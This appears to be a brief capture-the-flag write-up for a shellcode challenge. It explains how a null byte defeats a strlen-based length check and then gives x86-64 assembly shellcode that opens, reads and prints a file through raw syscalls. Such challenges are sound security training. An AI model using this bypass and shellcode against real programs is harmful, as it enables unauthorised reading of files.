## Description
Seemed quite difficult to get the length under 32 bytes. Then I saw that the length check stops at a null byte. 
So fgets can copy past null bytes, but strlen stops counting when it hits a null. So we can just use any shellcode that has a null byte in the first 32 bytes.
I also kept in the optimization to use 0x402016 instead of redefining it. 

## Exploit

```
.intel_syntax noprefix
.globl main
.type  main, @function
main:
    mov edi, 0x402016        /* Direct address with null bytes */
    push 2
    pop rax                  /* sys_open */
    xor esi, esi             /* O_RDONLY */
    xor edx, edx             /* mode = 0 */
    syscall
    
    mov edi, eax             /* fd */
    xor eax, eax             /* sys_read */
    mov dx, 0x041a           /* 1050 bytes */
    sub rsp, 0x041a          /* allocate stack space */
    mov rsi, rsp             /* stack buffer */
    syscall
    
    mov edx, eax             /* bytes_read */
    xor rax, rax                /* sys_write */
    inc rax
    mov edi, 1               /* stdout */
    syscall
```
